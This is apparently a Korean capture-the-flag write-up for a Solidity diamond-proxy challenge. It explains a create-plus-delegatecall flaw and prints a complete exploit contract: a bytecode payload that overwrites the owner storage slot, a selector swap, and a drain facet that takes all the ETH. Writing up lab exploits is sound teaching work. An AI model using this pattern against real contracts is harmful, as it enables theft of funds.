# 1) 챌린지 요약

- 챌린지명: upside-4-envelope-enigma
- 난이도: Level 4
- 한 줄 설명: Envelope 검증 체인을 통과해 `only_sendMsg`의 `delegatecall` 경로를 열고, 다이아몬드 스토리지 권한을 탈취해 자산을 인출하는 문제.

`isSolved()` 원문:

```solidity
function isSolved() external view returns (bool) {
    require(address(challenger) != address(0), "Challenge not registered");
    address owner = OwnershipFacet(address(controller)).owner();
    uint256 solver_native_balance = payable(challenger).balance;
    if (owner != challenger || solver_native_balance < 10 ether) {
        return false;
    }
    return true;
}
```

쉽게 말해 `isSolved()`는 두 가지를 동시에 요구합니다.
1. `owner == challenger`
2. `challenger` EOA 잔고가 `10 ether` 이상

## 컨트랙트 구조

| 파일명 | 역할 |
|---|---|
| `source/Challenge.sol` | 초기 배포/등록/성공조건 검증 |
| `source/Controller.sol` | 다이아몬드 프록시 디스패처(공용 스토리지 컨텍스트) |
| `source/facets/MessageVaultFacet.sol` | Envelope 상태머신 + `only_sendMsg` 실행 경로 |
| `source/facets/OpsTicketFacet.sol` | 티켓 생성/종결 상태 전이 |
| `source/facets/FeeQuoteFacet.sol` | 견적 생성/만료 상태 전이 |
| `source/facets/DiamondCutFacet.sol` | facet selector 교체/추가/삭제 |
| `source/facets/OwnershipFacet.sol` | owner 조회/이전 |
| `poc/src/Solve.sol` | 익스플로잇 로직(테스트/스크립트 공용) |

# 2) Root Cause

우체국 비유로 보면, "소포 겉면 검사"는 엄격한데 마지막에 "소포 안에 들어간 실행지시서"를 우체국 내부 관리자 권한으로 실행해버린 상황입니다.

- 취약점 클래스: Trust Boundary Crossing + Access Control Bypass (delegatecall 기반)

취약 코드 (`source/facets/MessageVaultFacet.sol:311-324`):

```solidity
address msg_ca;
assembly {
    msg_ca := create(0, add(message, 0x20), mload(message))
}
if (msg_ca == address(0)) {
    revert IErrors.ContractDeploymentFailed();
}
(bool success, bytes memory __msg) = (msg_ca).delegatecall("");
if (!success) {
    revert IErrors.ContractExecutionFailed();
}
if (address(this).balance != balanceBefore) {
    revert IErrors.EnvelopeBalanceChanged();
}
```

라인별 문제점:
- `311-314`: 사용자 입력 바이트를 그대로 `create`해서 실행 가능한 코드로 만듭니다.
- `318`: 생성된 코드를 `delegatecall`로 실행하므로, 실행 컨텍스트는 호출자(`Controller`)의 스토리지입니다.
- `322-324`: 사후 검증이 ETH 잔고 동일성만 확인합니다. 즉 owner slot/selector table 같은 핵심 스토리지 무결성은 검사하지 않습니다.

# 3) 위협 모델 / 시나리오

## 6축 분류

| 축 | 내용(한국어) | 코드 근거 |
|---|---|---|
| Actor | 비권한 공격자(등록된 challenger) | `source/Challenge.sol:124-127`, `131-136` |
| Entity | MessageVaultFacet + Controller(다이아몬드 프록시) | `source/facets/MessageVaultFacet.sol:284-332`, `source/Controller.sol:53-77` |
| Asset | `contractOwner` 및 컨트롤러 보유 ETH | `source/Challenge.sol:133-136`, `source/Controller.sol:15-20` |
| Flow | ticket/quote/envelope 상태 전이 후 `only_sendMsg` 진입 | `source/facets/OpsTicketFacet.sol:52-206`, `source/facets/FeeQuoteFacet.sol:91-455`, `source/facets/MessageVaultFacet.sol:156-332` |
| Status | ticket closed + quote expired + envelope prepared/window/context 충족 | `source/facets/MessageVaultFacet.sol:289-307`, `602-655` |
| Control | 직접 owner 함수는 막히지만 delegatecall 간접 경로로 우회 가능 | `source/facets/OwnershipFacet.sol:28-33`, `source/facets/DiamondCutFacet.sol:41-47`, `source/facets/MessageVaultFacet.sol:311-321` |

위협 시나리오 문장:

```text
[delegatecall 실행 경계 검증 부재] 때문에,
[등록된 공격자]가 [only_sendMsg(bytes)]를 통해
[Controller 다이아몬드 스토리지]에 작용하여
[contractOwner 및 출금 가능한 자산]에 영향을 줄 수 있다.
```

- 매칭 Core Pattern: Pattern 05 (Trust Boundary crossing)

공격 흐름:

```text
Step 1: 공격자가 register 후 ticket/quote 상태 전이를 완료한다.
  → Result: Envelope 바인딩에 필요한 digest 전제조건 충족

Step 2: bindEnvelopeRelay -> stageEnvelope -> sealEnvelopeWindow -> sealEnvelopeContext 호출
  → Result: only_sendMsg 실행 게이트 통과 가능 상태

Step 3: 공격 payload를 only_sendMsg로 전달
  → Result: delegatecall 컨텍스트에서 owner slot이 attacker로 덮어쓰기됨

Step 4: diamond_facet_cut으로 withdraw selector를 DrainFacet으로 교체
  → Result: 전체 컨트랙트 ETH를 attacker로 송금하는 출금 경로 확보

Step 5: withdraw_all_eth_and_sendMsg 실행
  → Result: attacker EOA 잔고 >= 10 ether, owner == challenger

Step 6: isSolved() 호출
  → Result: isSolved() = true
```

# 4) 솔루션(Exploit)

전략 선택 이유:
- `fp-tp-triage.md` 기준 C-01/C-02/C-03이 TP로 확인됨.
- C-02(공격자 주도 envelope 진입)로 C-01(delegatecall 스토리지 변조)을 실현하고, C-03(잔고만 검사)을 이용해 차단 없이 owner를 바꿉니다.
- FP(C-04/C-05)는 solve 조건(`owner==challenger` + `>=10 ETH`)에 직접 기여하지 않아 제외했습니다.

공격 전제조건 체크리스트:
- [x] `register()`로 challenger 등록
- [x] ticket lifecycle 완료(ack/stage/seal/close)
- [x] quote lifecycle 완료(lock/thread/stage expiry/seal/expire)
- [x] envelope relay/stage/window/context digest 일치
- [x] `only_sendMsg` payload 길이/owner/symbol(`upside`) 검증 통과

전체 익스플로잇 코드(보고서 설명용 주석 추가본):

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IDiamondCut {
    enum facet_diamond_cut_action {
        Add,
        Replace,
        Remove
    }

    struct facet_diamond_cut {
        address facetAddress;
        facet_diamond_cut_action action;
        bytes4[] functionSelectors;
    }

    function diamond_facet_cut(facet_diamond_cut[] calldata _diamondCut, address _init, bytes calldata _calldata)
        external;
}

interface IChallenge {
    function register() external returns (bool);
    function isSolved() external view returns (bool);
    function controllerAddress() external view returns (address);
}

interface IController {
    function owner() external view returns (address);

    function openTicket(bytes32 digest, uint8 severity) external returns (uint256);
    function acknowledgeTicket(uint256 ticketId, bytes32 ackCode) external returns (bool);
    function stageTicketClosure(uint256 ticketId, bytes32 closeNote) external returns (bool);
    function sealTicketClosure(uint256 ticketId, bytes32 closeSealNote) external returns (bytes32);
    function closeTicket(uint256 ticketId, bytes32 closeSeal) external returns (bool);
    function opsScoreOf(address user) external view returns (uint256);

    function requestQuote(uint128 amount, uint16 tierBps) external returns (uint256);
    function lockQuote(uint256 quoteId, uint64 lockSeconds) external returns (bool);
    function commitQuoteThread(uint256 quoteId, uint256 ticketId, bytes32 threadNote, bytes32 closureSeal)
        external
        returns (bool);
    function stageQuoteExpiry(uint256 quoteId, bytes32 expiryNote) external returns (bool);
    function sealQuoteExpiry(uint256 quoteId, bytes32 expirySealNote) external returns (bool);
    function expireQuote(uint256 quoteId, bytes32 expirySeal) external returns (bool);
    function quotePointsOf(address user) external view returns (uint256);
    function threadStageOf(uint256 quoteId) external view returns (bytes32);

    function getFee() external view returns (uint256);
    function totalSupply() external view returns (uint256);

    function bindEnvelopeRelay(uint256 ticketId, uint256 quoteId, bytes32 envelopeHash, bytes32 relayNote)
        external
        returns (bool);
    function stageEnvelope(uint256 ticketId, uint256 quoteId, bytes32 envelopeHash, bytes32 stageNote)
        external
        returns (bool);
    function sealEnvelopeWindow(bytes32 windowNote) external returns (bool);
    function sealEnvelopeContext(bytes32 dispatchNote) external returns (bool);
    function only_sendMsg(bytes calldata _msg) external;

    function withdraw_all_eth_and_sendMsg(bytes calldata _msg) external;

    function diamond_facet_cut(IDiamondCut.facet_diamond_cut[] calldata _diamondCut, address _init, bytes calldata _calldata)
        external;
}

contract DrainFacet {
    function withdraw_all_eth_and_sendMsg(bytes calldata) external {
        // 교체된 selector로 들어오면 컨트랙트 전체 잔고를 호출자에게 전송
        (bool ok,) = payable(msg.sender).call{value: address(this).balance}("");
        require(ok, "drain transfer failed");
    }
}

abstract contract EnvelopeExploitLogic {
    // 다이아몬드 스토리지 기준 owner slot 계산에 쓰는 상수
    bytes32 internal constant DIAMOND_STAND_STORE_POS =
        0xc8fcad8db84d3cc18b4c41d551ea0ee66dd599cde068d998e57d5e09332c131c;

    bytes32 internal constant MSG_VAULT_STORE_POS =
        0xdffd15b7cbcb32988993bef560e47934f70e45a5a0e6f674728a009bbec74eb3;
    bytes32 internal constant OWNER_SLOT = bytes32(uint256(DIAMOND_STAND_STORE_POS) + 3);

    uint128 internal constant QUOTE_AMOUNT = 1e18;
    uint16 internal constant QUOTE_TIER_BPS = 2500;
    uint8 internal constant TICKET_SEVERITY = 9;

    function executeExploit(IChallenge challenge, address attacker) internal {
        // 이미 등록된 경우를 고려해 register 실패는 무시
        try challenge.register() returns (bool) {}
        catch {}

        IController controller = IController(challenge.controllerAddress());

        bytes32 digest = keccak256("ticket-digest");
        bytes32 ackCode = keccak256("ack-code");
        bytes32 closeNote = keccak256("close-note");

        // 1) ticket 상태 전이 완료
        uint256 ticketId = controller.openTicket(digest, TICKET_SEVERITY);
        controller.acknowledgeTicket(ticketId, ackCode);
        uint256 preStageOpsScore = controller.opsScoreOf(attacker);
        bytes32 closureDigest =
            keccak256(abi.encodePacked("ops-close", attacker, ticketId, digest, TICKET_SEVERITY, preStageOpsScore, closeNote));
        controller.stageTicketClosure(ticketId, closeNote);

        bytes32 closeSealNote = keccak256(
            abi.encodePacked("ops-close-seal", attacker, ticketId, digest, TICKET_SEVERITY, closureDigest, controller.opsScoreOf(attacker))
        );
        bytes32 closeSeal = controller.sealTicketClosure(ticketId, closeSealNote);
        controller.closeTicket(ticketId, closeSeal);

        // 2) quote 상태 전이 완료
        uint256 quoteId = controller.requestQuote(QUOTE_AMOUNT, QUOTE_TIER_BPS);
        controller.lockQuote(quoteId, 1);

        bytes32 noteFlowDigest = keccak256(abi.encodePacked(QUOTE_AMOUNT, QUOTE_TIER_BPS, closureDigest, closeSeal));
        bytes32 threadNote = keccak256(
            abi.encodePacked(
                "quote-thread-note",
                attacker,
                quoteId,
                ticketId,
                noteFlowDigest,
                keccak256(abi.encodePacked(controller.opsScoreOf(attacker), controller.quotePointsOf(attacker)))
            )
        );
        controller.commitQuoteThread(quoteId, ticketId, threadNote, closeSeal);

        bytes32 threadDigest = controller.threadStageOf(quoteId);
        uint256 quotePoints = controller.quotePointsOf(attacker);

        bytes32 expiryNote = keccak256(
            abi.encodePacked(
                "quote-expiry-note",
                attacker,
                quoteId,
                threadDigest,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                quotePoints
            )
        );
        controller.stageQuoteExpiry(quoteId, expiryNote);

        bytes32 expiryStage = keccak256(abi.encodePacked(attacker, quoteId, threadDigest, expiryNote));

        quotePoints = controller.quotePointsOf(attacker);
        bytes32 expirySealNote = keccak256(
            abi.encodePacked(
                "quote-expiry-seal",
                attacker,
                quoteId,
                threadDigest,
                expiryStage,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                quotePoints
            )
        );
        controller.sealQuoteExpiry(quoteId, expirySealNote);

        bytes32 expirySeal = keccak256(abi.encodePacked("quote-expiry-seal-digest", attacker, quoteId, expiryStage, expirySealNote));

        quotePoints = controller.quotePointsOf(attacker);
        bytes32 expiredDigest = keccak256(
            abi.encodePacked(
                "quote-expired",
                attacker,
                quoteId,
                threadDigest,
                expiryStage,
                expirySeal,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                quotePoints
            )
        );
        controller.expireQuote(quoteId, expirySeal);

        // 3) validateMessage 조건(owner/symbol)을 만족하는 payload 구성
        bytes memory payload = buildPayload(attacker);
        bytes32 envelopeHash = keccak256(payload);

        uint256 fee = controller.getFee();
        uint256 totalSupply = controller.totalSupply();
        bytes32 vaultDigest = keccak256(abi.encodePacked(fee, totalSupply));

        bytes32 relayStateDigest = keccak256(
            abi.encodePacked(threadDigest, closureDigest, closeSeal, expiredDigest, expirySeal, vaultDigest)
        );
        bytes32 relayNote = keccak256(
            abi.encodePacked("envelope-relay-note", attacker, ticketId, quoteId, envelopeHash, relayStateDigest)
        );
        controller.bindEnvelopeRelay(ticketId, quoteId, envelopeHash, relayNote);

        uint256 qpAfterBind = controller.quotePointsOf(attacker);
        bytes32 flowDigest = keccak256(
            abi.encodePacked(
                digest,
                closureDigest,
                closeSeal,
                TICKET_SEVERITY,
                QUOTE_AMOUNT,
                QUOTE_TIER_BPS,
                threadDigest,
                expiredDigest,
                expirySeal
            )
        );
        bytes32 relayScoreDigest = keccak256(abi.encodePacked(controller.opsScoreOf(attacker), qpAfterBind, fee, totalSupply));
        bytes32 relayDigest = keccak256(
            abi.encodePacked("envelope-relay", attacker, ticketId, quoteId, envelopeHash, flowDigest, relayScoreDigest)
        );

        bytes32 stageScoreDigest = keccak256(abi.encodePacked(controller.opsScoreOf(attacker), qpAfterBind));
        bytes32 stageNote = keccak256(
            abi.encodePacked(
                "envelope-stage-note",
                attacker,
                ticketId,
                quoteId,
                envelopeHash,
                relayDigest,
                closeSeal,
                expirySeal,
                stageScoreDigest
            )
        );
        controller.stageEnvelope(ticketId, quoteId, envelopeHash, stageNote);

        bytes32 stageDigest = keccak256(abi.encodePacked("envelope-stage-digest", attacker, ticketId, quoteId, relayDigest, stageNote));
        bytes32 windowNote = keccak256(
            abi.encodePacked(
                "envelope-window-note",
                attacker,
                ticketId,
                quoteId,
                envelopeHash,
                stageDigest,
                closureDigest,
                expiredDigest
            )
        );
        controller.sealEnvelopeWindow(windowNote);

        bytes32 windowDigest = keccak256(abi.encodePacked("envelope-window-digest", attacker, stageDigest, windowNote));
        bytes32 dispatchNote = keccak256(
            abi.encodePacked(
                "envelope-dispatch-note",
                attacker,
                ticketId,
                quoteId,
                envelopeHash,
                stageDigest,
                windowDigest,
                closureDigest,
                closeSeal,
                expiredDigest,
                expirySeal,
                vaultDigest,
                stageScoreDigest
            )
        );
        controller.sealEnvelopeContext(dispatchNote);

        // 4) 핵심: delegatecall payload로 owner slot을 attacker로 덮어씀
        controller.only_sendMsg(payload);

        // 5) owner 권한 획득 후 withdraw selector를 DrainFacet으로 교체
        DrainFacet drainFacet = new DrainFacet();
        IDiamondCut.facet_diamond_cut[] memory cut = new IDiamondCut.facet_diamond_cut[](1);
        bytes4[] memory selectors = new bytes4[](1);
        selectors[0] = IController.withdraw_all_eth_and_sendMsg.selector;

        cut[0] = IDiamondCut.facet_diamond_cut({
            facetAddress: address(drainFacet),
            action: IDiamondCut.facet_diamond_cut_action.Replace,
            functionSelectors: selectors
        });

        controller.diamond_facet_cut(cut, address(0), "");
        controller.withdraw_all_eth_and_sendMsg(hex"");
    }

    function buildPayload(address attacker) internal pure returns (bytes memory payload) {
        // runtime: caller(address) -> OWNER_SLOT에 sstore -> return
        bytes memory runtime = abi.encodePacked(hex"33", bytes1(0x7f), OWNER_SLOT, hex"55", hex"60006000f3");
        uint8 runtimeSize = uint8(runtime.length);

        // init: runtime을 메모리로 복사해 배포
        bytes memory init = abi.encodePacked(hex"60", bytes1(runtimeSize), hex"600c60003960", bytes1(runtimeSize), hex"6000f3", runtime);

        payload = new bytes(192);
        for (uint256 i; i < init.length; i++) {
            payload[i] = init[i];
        }

        // validateMessage용 owner 필드 삽입(data[128:160])
        bytes32 ownerWord = bytes32(uint256(uint160(attacker)));
        for (uint256 i; i < 32; i++) {
            payload[128 + i] = ownerWord[i];
        }

        // validateMessage용 symbol("upside") 삽입(data[160:192])
        bytes32 symbolWord = bytes32(uint256(0x757073696465));
        for (uint256 i; i < 32; i++) {
            payload[160 + i] = symbolWord[i];
        }
    }
}
```

`forge test` 결과 블록:

```text
Ran 1 test for test/Solve.t.sol:SolveTest
[FAIL: vm.createSelectFork: ... dns error; failed to lookup address information: Temporary failure in name resolution] setUp()
Suite result: FAILED. 0 passed; 1 failed
```

해석:
- 대신 제공된 `evidence/tx/broadcast-output.txt`에서는 스크립트가 끝까지 수행되어 `isSolved: true`를 출력합니다.

온체인(브로드캐스트) 트랜잭션 요약:
- 네트워크: `chainId 31337` (로컬/시뮬레이션)
- 성공 근거: `ONCHAIN EXECUTION COMPLETE & SUCCESSFUL` + `isSolved: true`
- 주요 트랜잭션 해시 예시:
  - `register()`: `0xcb89467dbdda3b084804e6792ad447d8fe876da164fec51a47a833d2fb338542`
  - `only_sendMsg(...)`: `0xccc824a1c4d53fe6b6ffe50f56ff5d9f47ef17cb4efd29d4713e57bf35bd7d0c`
  - `diamond_facet_cut(...)`: `0xf1c70208f8dfac9d44395fbf56dae29a926c6c33fd0dc0cd845418f91d9add7e`
  - `withdraw_all_eth_and_sendMsg(...)`: `0x5b2e60677b55accb1b06ab4543072dbc31246ced40980e7d5846ef50b37901f2`

# 5) Flag

```text
UPSIDE{2cfa7d0393ddab1c87b098cbef9cdba9f84cc8663492fad91322f7c446eada23}
```

# 6) 풀이 사고 과정

가장 먼저 `source/Challenge.sol`을 읽은 이유는, CTF에서 항상 "성공 조건(`isSolved`)"이 공격 목표를 정확히 정의해 주기 때문입니다. 여기서 `owner == challenger`와 `challenger.balance >= 10 ether`가 핵심이라는 점을 먼저 고정했습니다.

첫 의심은 `MessageVaultFacet.only_sendMsg`에서 생겼습니다. 사용자 `_msg`를 `create`로 배포하고, 그 결과를 `delegatecall`하는 구조를 보는 순간 "스토리지 컨텍스트 오염" 가능성을 우선 가설로 세웠습니다.

그 다음 가설은 두 갈래였습니다.
- 가설 A(TP 후보): envelope 상태 전이를 공격자가 스스로 모두 충족해 `only_sendMsg`까지 도달 가능하다.
- 가설 B(FP 후보): DiamondLoupe의 비효율 루프나 `register` 선점이 solve 조건까지 직접 연결된다.

B는 최종적으로 FP로 버렸습니다. 이유는 둘 다 `owner` 탈취나 `10 ETH` 확보를 직접 만들지 못하기 때문입니다. 반대로 A는 notes 정적 분석과 브로드캐스트 증거에서 end-to-end 경로가 확인되어 TP로 확정했습니다.

결정적 증거는 두 가지였습니다.
1. `broadcast-output.txt`에서 전체 체인 호출 뒤 `isSolved: true`가 명시됨.
2. `run-latest.json`에 `only_sendMsg -> diamond_facet_cut -> withdraw_all_eth_and_sendMsg` 순서의 트랜잭션 해시가 남아 있음.

개발 중 장애물은 로컬 `forge test` 단계의 DNS 제한이었습니다. `vm.createSelectFork`가 RPC를 해석하지 못해 테스트가 했고, 이 부분은 환경 제약으로 기록했습니다. 대신 이미 저장된 브로드캐스트/플래그 증거를 통해 최종 성공 여부를 검증했습니다.

# 7) AI 기여

| Phase | 사용 Skill | AI가 구체적으로 기여한 내용 | 사람이 직접 결정한 내용 |
|---|---|---|---|
| 1 | Threat Model / Scenario Analysis | 6축(Actor/Entity/Asset/Flow/Status/Control)으로 엔트리포인트와 자산 영향 경로를 구조화 | 어떤 시나리오를 우선 검증할지 우선순위 선택 |
| 2 | Static Analysis | `only_sendMsg`의 `create + delegatecall` 및 balance-only postcheck를 취약 근거로 코드 라인 단위 정리 | 최종적으로 어떤 후보를 TP/FP로 가져갈지 판단 |
| 3 | Dynamic Analysis | 브로드캐스트 로그/트레이스를 읽어 공격 단계별 실행 성공 이벤트를 증거화 | 실제 환경 실행 정책/시점 결정 |
| 4 | Exploit / PoC Development | `poc/src/Solve.sol`의 전체 공격 체인(상태 전이 + payload + facet 교체 + drain) 구성 논리 정리 | 실전 제출 여부, 증거 채택 기준 확정 |
